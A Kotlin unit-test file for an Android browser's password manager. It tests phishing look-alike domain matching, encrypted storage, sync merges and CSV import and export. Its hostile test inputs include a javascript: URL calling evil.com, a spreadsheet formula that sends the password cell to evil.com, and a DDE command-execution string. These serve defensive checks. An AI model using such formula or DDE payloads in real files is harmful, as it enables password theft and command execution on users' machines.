package com.example.liquidsurf.hostile

import android.content.Context
import com.example.liquidsurf.data.PasswordStore
import com.example.liquidsurf.data.SavedLogin
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.RuntimeEnvironment
import java.io.File

/** The password manager: site matching (phishing look-alikes), saving, sync merges, CSV import and export. */
@RunWith(RobolectricTestRunner::class)
class PasswordStoreHostileTest {
    private lateinit var context: Context

    @Before fun setUp() {
        FakeAndroidKeyStore.install()
        context = RuntimeEnvironment.getApplication()
        reset()
    }

    @After fun tearDown() { reset(); PasswordStore.plainHttpToo = false }

    private fun reset() {
        PasswordStore.logins.clear()
        Peek.setField(PasswordStore, "loaded", false)
        File(context.filesDir, "passwords.sealed").delete()
        File(context.filesDir, "passwords.sealed.tmp").delete()
    }

    /**
     * The store writes a temp file and renames it over the old one. On Android that replaces it; on the Windows
     * machine running these tests File.renameTo refuses to replace, so the last write is left in the temp file.
     * Put it in place, as Android would have.
     */
    private fun settle() {
        val tmp = File(context.filesDir, "passwords.sealed.tmp")
        if (tmp.exists()) java.nio.file.Files.move(tmp.toPath(), File(context.filesDir, "passwords.sealed").toPath(), java.nio.file.StandardCopyOption.REPLACE_EXISTING)
    }

    /** Forget what is in memory, as a new start of the app would. */
    private fun restart() {
        settle()
        PasswordStore.logins.clear()
        Peek.setField(PasswordStore, "loaded", false)
        PasswordStore.ensure(context)
    }

    private fun login(host: String, user: String, pass: String, saved: Long = 0, used: Long = 0) =
        SavedLogin(java.util.UUID.randomUUID().toString(), host, "https://$host/", host, user, pass, "", saved, used)

    // ------------------------------------------------------------- which site a page is

    @Test fun hostOfSecurePages() {
        assertEquals("example.com", PasswordStore.hostOf("https://www.example.com/login?x=1"))
        assertEquals("example.com", PasswordStore.hostOf("HTTPS://EXAMPLE.COM"))
        assertEquals("login.example.com", PasswordStore.hostOf("https://login.example.com/"))
        assertEquals("example.com", PasswordStore.hostOf("  example.com  "))
        assertEquals("example.com", PasswordStore.hostOf("https://example.com:8443/a"))
    }

    @Test fun hostOfRefusesInsecureAndOddSchemes() {
        listOf("http://example.com", "ftp://example.com", "file:///sdcard/x.html", "content://a.b/c", "intent://example.com#Intent;end",
            "android://hash@com.app/", "about:blank", "", "   ", "https://", "https://localhost/", "https://com",
        ).forEach { assertNull(it, PasswordStore.hostOf(it)) }
    }

    @Test fun hostOfPlainHttpOnlyWhenTestsAskForIt() {
        PasswordStore.plainHttpToo = true
        assertEquals("example.com", PasswordStore.hostOf("http://example.com/"))
    }

    @Test fun schemelessJavascriptOrDataIsNotASite() {
        listOf("javascript:alert(document.cookie)", "data:text/html,<b>x</b>", "javascript:fetch('https://evil.com')",
            "vbscript:msgbox", "blob:https://example.com/123").forEach {
            val h = PasswordStore.hostOf(it)
            assertTrue("$it -> $h", h == null || h.endsWith("example.com").not())
        }
    }

    @Test fun userInfoDoesNotFoolTheHost() {
        assertEquals("evil.com", PasswordStore.hostOf("https://paypal.com@evil.com/"))
        assertEquals("evil.com", PasswordStore.hostOf("https://paypal.com:pw@evil.com/"))
    }

    @Test fun lookAlikeDomainsGetNothing() {
        PasswordStore.save(context, "paypal.com", "https://paypal.com/", "bob", "secret")
        listOf(
            "https://paypal.com.evil.com/", "https://evil-paypal.com/", "https://paypal.co/", "https://paypa1.com/",
            "https://xn--pypal-4ve.com/", "https://pаypal.com/" /* Cyrillic a */, "https://login.paypal.com/",
            "https://paypal.community/", "https://wwwpaypal.com/", "https://www.paypal.com.evil.com/",
        ).forEach { url -> assertTrue(url, PasswordStore.forHost(context, PasswordStore.hostOf(url)).isEmpty()) }
    }

    @Test fun wwwAndCaseShareLogins() {
        PasswordStore.save(context, "paypal.com", "https://paypal.com/", "bob", "secret")
        assertEquals(1, PasswordStore.forHost(context, PasswordStore.hostOf("https://WWW.PayPal.com/signin")).size)
        assertEquals(1, PasswordStore.forHost(context, "WWW.PAYPAL.COM").size)
    }

    @Test fun forHostNullGivesNothing() {
        PasswordStore.save(context, "a.com", "https://a.com/", "u", "p")
        assertTrue(PasswordStore.forHost(context, null).isEmpty())
        assertTrue(PasswordStore.forHost(context, "").isEmpty())
    }

    @Test fun forHostPutsTheLastUsedFirst() {
        PasswordStore.applySync(context, listOf(login("a.com", "old", "1", saved = 100), login("a.com", "new", "2", saved = 50, used = 500)))
        assertEquals(listOf("new", "old"), PasswordStore.forHost(context, "a.com").map { it.username })
    }

    @Test fun bug_trailingDotIsTheSameSite() {
        assertEquals("bank.com", PasswordStore.hostOf("https://bank.com./"))
    }

    @Test fun bug_idnHostIsStoredAsTheBrowserReportsIt() {
        assertEquals("xn--bcher-kva.de", PasswordStore.hostOf("https://bücher.de/"))
    }

    // ------------------------------------------------------------- saving

    @Test fun saveAddsThenUpdatesOnlyWhenThePasswordChanges() {
        assertTrue(PasswordStore.save(context, "a.com", "https://a.com/", "u", "p1"))
        assertFalse(PasswordStore.save(context, "a.com", "https://a.com/", "u", "p1"))
        assertTrue(PasswordStore.save(context, "a.com", "https://a.com/", "u", "p2"))
        assertEquals(1, PasswordStore.logins.size)
        assertEquals("p2", PasswordStore.logins[0].password)
    }

    @Test fun emptyPasswordIsNeverSaved() {
        assertFalse(PasswordStore.save(context, "a.com", "https://a.com/", "u", ""))
        assertTrue(PasswordStore.logins.isEmpty())
    }

    @Test fun userNamesAreCaseSensitiveAndEmptyIsAllowed() {
        PasswordStore.save(context, "a.com", "", "Bob", "1")
        PasswordStore.save(context, "a.com", "", "bob", "2")
        PasswordStore.save(context, "a.com", "", "", "3")
        assertEquals(3, PasswordStore.logins.size)
    }

    @Test fun nameDefaultsToHost() {
        PasswordStore.save(context, "a.com", "", "u", "p", name = "  ")
        assertEquals("a.com", PasswordStore.logins[0].name)
    }

    @Test fun savedLoginsSurviveARestartSealed() {
        PasswordStore.save(context, "a.com", "https://a.com/", "u", "pässwörd🔑", note = "line1\nline2")
        val raw = File(context.filesDir, "passwords.sealed").readBytes()
        assertFalse(String(raw, Charsets.ISO_8859_1).contains("a.com"))
        restart()
        assertEquals("pässwörd🔑", PasswordStore.logins.single().password)
        assertEquals("line1\nline2", PasswordStore.logins.single().note)
    }

    @Test fun damagedFileStartsEmptyWithoutCrashing() {
        File(context.filesDir, "passwords.sealed").writeBytes(ByteArray(40) { 7 })
        restart()
        assertTrue(PasswordStore.logins.isEmpty())
        File(context.filesDir, "passwords.sealed").writeBytes(ByteArray(3))
        restart()
        assertTrue(PasswordStore.logins.isEmpty())
    }

    @Test fun fileFromAnotherPhoneKeyCannotBeRead() {
        PasswordStore.save(context, "a.com", "", "u", "p")
        FakeAndroidKeyStore.reset()          // a restore onto another phone: the keystore key is gone
        restart()
        assertTrue(PasswordStore.logins.isEmpty())
    }

    @Test fun usedMovesTheTime() {
        PasswordStore.save(context, "a.com", "", "u", "p")
        val id = PasswordStore.logins[0].id
        PasswordStore.used(context, id)
        assertTrue(PasswordStore.logins[0].used > 0)
        PasswordStore.used(context, "no-such-id")      // nothing happens
        assertEquals(1, PasswordStore.logins.size)
    }

    @Test fun deleteAndDeleteAll() {
        PasswordStore.save(context, "a.com", "", "u", "p")
        PasswordStore.save(context, "b.com", "", "u", "p")
        PasswordStore.delete(context, PasswordStore.logins[0].id)
        assertEquals(listOf("b.com"), PasswordStore.logins.map { it.host })
        PasswordStore.deleteAll(context)
        restart()
        assertTrue(PasswordStore.logins.isEmpty())
    }

    @Test fun bug_deleteBeforeAnythingElseKeepsTheOthers() {
        PasswordStore.save(context, "a.com", "", "u", "p")
        PasswordStore.save(context, "b.com", "", "u", "p")
        val keepId = PasswordStore.logins[1].id
        // New process: nothing read yet.
        settle()
        PasswordStore.logins.clear(); Peek.setField(PasswordStore, "loaded", false)
        PasswordStore.delete(context, "some-other-id")
        restart()
        assertEquals(listOf(keepId), PasswordStore.logins.map { it.id }.filter { it == keepId })
        assertEquals(2, PasswordStore.logins.size)
    }

    @Test fun neverSites() {
        PasswordStore.offerEverywhereAgain(context)
        assertFalse(PasswordStore.isNever(context, "a.com"))
        PasswordStore.never(context, "a.com"); PasswordStore.never(context, "b.com")
        assertTrue(PasswordStore.isNever(context, "a.com"))
        assertEquals(setOf("a.com", "b.com"), PasswordStore.neverSites(context))
        PasswordStore.offerEverywhereAgain(context)
        assertTrue(PasswordStore.neverSites(context).isEmpty())
    }

    // ------------------------------------------------------------- generator and warnings

    @Test fun generatedPasswordsAreStrongAndVaried() {
        val all = (1..500).map { PasswordStore.generate() }
        assertEquals(500, all.toSet().size)
        all.forEach { p ->
            assertEquals(18, p.length)
            assertTrue(p, p.any { it.isUpperCase() } && p.any { it.isLowerCase() } && p.any { it.isDigit() } && p.any { it in "-_!@#$%" })
            assertFalse(p, p.any { it in "Il1O0" })
            assertNull(PasswordStore.warning(login("a.com", "u", p), emptyList()))
        }
    }

    @Test fun warnings() {
        val weak = login("a.com", "u", "short")
        assertEquals("Weak", PasswordStore.warning(weak, listOf(weak)))
        assertEquals("Weak", PasswordStore.warning(login("a.com", "u", "MyPassword2024!"), emptyList()))
        val x = login("a.com", "u", "Unique-Strong-99"); val y = login("b.com", "u", "Unique-Strong-99")
        assertEquals("Reused", PasswordStore.warning(x, listOf(x, y)))
        // Same site, two accounts with one password: not "reused" across sites.
        val z = login("a.com", "other", "Unique-Strong-99")
        assertNull(PasswordStore.warning(x, listOf(x, z)))
        assertNull(PasswordStore.warning(login("a.com", "u", "8chars!!"), emptyList()))
        assertEquals("Weak", PasswordStore.warning(login("a.com", "u", "7chars!"), emptyList()))
    }

    // ------------------------------------------------------------- sync merges

    @Test fun applySyncAddsAndKeepsLocalId() {
        PasswordStore.save(context, "a.com", "", "u", "old")
        val localId = PasswordStore.logins[0].id
        PasswordStore.applySync(context, listOf(login("a.com", "u", "new", saved = System.currentTimeMillis() + 10_000), login("b.com", "u", "p", saved = 1)))
        assertEquals("new", PasswordStore.logins.first { it.host == "a.com" }.password)
        assertEquals(localId, PasswordStore.logins.first { it.host == "a.com" }.id)
        assertEquals(2, PasswordStore.logins.size)
    }

    @Test fun applySyncKeepsTheNewerLocalPassword() {
        PasswordStore.save(context, "a.com", "", "u", "mine")
        PasswordStore.applySync(context, listOf(login("a.com", "u", "theirs", saved = 5)))
        assertEquals("mine", PasswordStore.logins.single().password)
    }

    @Test fun removeSyncRemovesOnlyMatching() {
        PasswordStore.save(context, "a.com", "", "u", "p")
        PasswordStore.save(context, "b.com", "", "u", "p")
        PasswordStore.removeSync(context) { it.host == "a.com" }
        assertEquals(listOf("b.com"), PasswordStore.logins.map { it.host })
        PasswordStore.removeSync(context) { false }
        assertEquals(1, PasswordStore.logins.size)
    }

    /**
     * Phone A changes the password at t=100. Phone B still has the old one and fills it at t=200 (the sign-in fails).
     * "used" counts as newer than "saved", so B keeps the old password, and its next sync sends it back over A's new one.
     */
    @Test fun bug_aFillDoesNotBeatANewerPasswordChange() {
        PasswordStore.applySync(context, listOf(login("bank.com", "bob", "old-password", saved = 50, used = 200)))
        PasswordStore.applySync(context, listOf(login("bank.com", "bob", "NEW-password", saved = 100, used = 0)))
        assertEquals("NEW-password", PasswordStore.logins.single().password)
    }

    @Test fun applySyncTieKeepsLocal() {
        PasswordStore.applySync(context, listOf(login("a.com", "u", "first", saved = 10)))
        PasswordStore.applySync(context, listOf(login("a.com", "u", "second", saved = 10)))
        assertEquals("first", PasswordStore.logins.single().password)
    }

    @Test fun bug_syncedHostWithWwwIsStillOffered() {
        PasswordStore.applySync(context, listOf(login("WWW.Example.com", "u", "p", saved = 1)))
        assertEquals(1, PasswordStore.forHost(context, "example.com").size)
    }

    // ------------------------------------------------------------- CSV parsing

    @Test fun csvBasics() {
        assertEquals(listOf(listOf("a", "b", "c")), PasswordStore.parseCsv("a,b,c"))
        assertEquals(listOf(listOf("a", "", "c")), PasswordStore.parseCsv("a,,c\n"))
        assertEquals(listOf(listOf("a,b", "say \"hi\"", "x\ny")), PasswordStore.parseCsv("\"a,b\",\"say \"\"hi\"\"\",\"x\ny\""))
        assertEquals(listOf(listOf("1", "2"), listOf("3", "4")), PasswordStore.parseCsv("1,2\r\n3,4\r\n"))
        assertEquals(listOf(listOf("1"), listOf("2")), PasswordStore.parseCsv("1\r2"))
        assertTrue(PasswordStore.parseCsv("").isEmpty())
        assertTrue(PasswordStore.parseCsv("\n\n,,\n").isEmpty())
    }

    @Test fun csvByteOrderMarkIsDropped() {
        assertEquals("name", PasswordStore.parseCsv("﻿name,url\n")[0][0])
    }

    @Test fun csvTrailingCommaKeepsTheEmptyLastCell() {
        assertEquals(listOf("a", "b", ""), PasswordStore.parseCsv("a,b,\n")[0])
        assertEquals(listOf("a", "b", ""), PasswordStore.parseCsv("a,b,")[0])
    }

    @Test fun csvUnclosedQuoteSwallowsTheRestWithoutCrashing() {
        val rows = PasswordStore.parseCsv("a,\"b,c\nd,e")
        assertEquals(1, rows.size)
        assertEquals("b,c\nd,e", rows[0][1])
    }

    @Test fun csvHugeInput() {
        val text = buildString { append("url,username,password\n"); repeat(20_000) { append("https://s$it.com,u$it,p$it\n") } }
        assertEquals(20_001, PasswordStore.parseCsv(text).size)
    }

    // ------------------------------------------------------------- CSV import

    @Test fun googlePasswordManagerExport() {
        val csv = "name,url,username,password,note\n" +
            "example.com,https://example.com/login,bob,hunter2,\n" +
            "App,android://abc@com.example.app/,bob,x,\n" +
            "Router,http://192.168.1.1/,admin,admin,\n" +
            "\"Shop, Inc\",https://shop.com/,\"a,b\",\"p\"\"q\",\"multi\nline\"\n"
        val r = PasswordStore.importCsv(context, csv)
        assertEquals(2, r.added); assertEquals(0, r.updated); assertEquals(2, r.skipped)
        val shop = PasswordStore.logins.first { it.host == "shop.com" }
        assertEquals("a,b", shop.username); assertEquals("p\"q", shop.password); assertEquals("multi\nline", shop.note); assertEquals("Shop, Inc", shop.name)
    }

    @Test fun bitwardenAndFirefoxHeaders() {
        val bw = "folder,favorite,type,name,notes,fields,reprompt,login_uri,login_username,login_password,login_totp\n" +
            ",,login,Mail,,,0,https://mail.com/,me@x.com,pw1,\n"
        assertEquals(1, PasswordStore.importCsv(context, bw).added)
        val ff = "\"url\",\"username\",\"password\",\"httpRealm\",\"formActionOrigin\",\"guid\",\"timeCreated\",\"timeLastUsed\",\"timePasswordChanged\"\n" +
            "\"https://ff.com\",\"me\",\"pw2\",,\"https://ff.com\",\"{x}\",\"1\",\"1\",\"1\"\n"
        assertEquals(1, PasswordStore.importCsv(context, ff).added)
        assertEquals(setOf("mail.com", "ff.com"), PasswordStore.logins.map { it.host }.toSet())
    }

    @Test fun headerCaseAndSpacesDoNotMatter() {
        val csv = " URL , UserName , PASSWORD \nhttps://a.com,u,p\n"
        assertEquals(1, PasswordStore.importCsv(context, csv).added)
    }

    @Test fun missingColumnsImportNothing() {
        assertEquals(0, PasswordStore.importCsv(context, "name,username\nx,y\n").count)
        assertEquals(0, PasswordStore.importCsv(context, "url,username\nhttps://a.com,y\n").count)
        assertEquals(0, PasswordStore.importCsv(context, "").count)
        assertEquals(0, PasswordStore.importCsv(context, "url,password\n").count)
        assertEquals(0, PasswordStore.importCsv(context, "garbage\u0000\u0001").count)
    }

    @Test fun shortRowsAreSkippedNotCrashing() {
        val r = PasswordStore.importCsv(context, "name,url,username,password\nonly-name\nn,https://a.com\n")
        assertEquals(0, r.added); assertEquals(2, r.skipped)
    }

    @Test fun reimportCountsUpdatesAndSkips() {
        val csv = "url,username,password\nhttps://a.com,u,1\n"
        assertEquals(1, PasswordStore.importCsv(context, csv).added)
        val again = PasswordStore.importCsv(context, csv)
        assertEquals(0, again.added); assertEquals(0, again.updated); assertEquals(1, again.skipped)
        val changed = PasswordStore.importCsv(context, "url,username,password\nhttps://a.com,u,2\n")
        assertEquals(1, changed.updated)
    }

    @Test fun duplicateRowsInOneFileUpdate() {
        val r = PasswordStore.importCsv(context, "url,username,password\nhttps://a.com,u,1\nhttps://www.a.com/x,u,2\n")
        assertEquals(1, r.added); assertEquals(1, r.updated)
        assertEquals("2", PasswordStore.logins.single().password)
    }

    @Test fun schemelessUrlIsTreatedAsHttps() {
        assertEquals(1, PasswordStore.importCsv(context, "url,username,password\nexample.org,u,p\n").added)
        assertEquals("example.org", PasswordStore.logins.single().host)
    }

    @Test fun bug_javascriptUrlRowIsSkipped() {
        val r = PasswordStore.importCsv(context, "url,username,password\njavascript:alert(1),u,p\n\"javascript:alert(document.domain)//.com\",u,p\n")
        assertEquals(0, r.added)
    }

    @Test fun bug_passwordSpacesAreKept() {
        PasswordStore.importCsv(context, "url,username,password\nhttps://a.com,u,\" pass word \"\n")
        assertEquals(" pass word ", PasswordStore.logins.single().password)
    }

    // ------------------------------------------------------------- CSV export

    @Test fun exportRoundTripsThroughImport() {
        PasswordStore.save(context, "a.com", "https://a.com/x", "u,1", "p\"2", name = "A, Inc", note = "n\n3")
        PasswordStore.save(context, "b.com", "", "u", "p")
        val csv = PasswordStore.exportCsv()
        assertTrue(csv.startsWith("name,url,username,password,note\n"))
        assertTrue(csv.contains("https://b.com/"))          // blank url gets the site's address
        reset()
        val r = PasswordStore.importCsv(context, csv)
        assertEquals(2, r.added)
        val a = PasswordStore.logins.first { it.host == "a.com" }
        assertEquals("u,1", a.username); assertEquals("p\"2", a.password); assertEquals("A, Inc", a.name); assertEquals("n\n3", a.note)
    }

    @Test fun exportOfNothingIsJustTheHeader() {
        assertEquals("name,url,username,password,note\n", PasswordStore.exportCsv())
    }

    @Test fun bug_exportNeutralisesFormulas() {
        PasswordStore.save(context, "a.com", "https://a.com/", "u", "p", name = "=HYPERLINK(\"https://evil.com/?\"&D2,\"x\")", note = "+cmd|' /C calc'!A0")
        val row = PasswordStore.exportCsv().lines()[1]
        assertFalse(row, row.startsWith("=") || row.contains(",=") || row.contains(",+") || row.contains("\"="))
    }
}
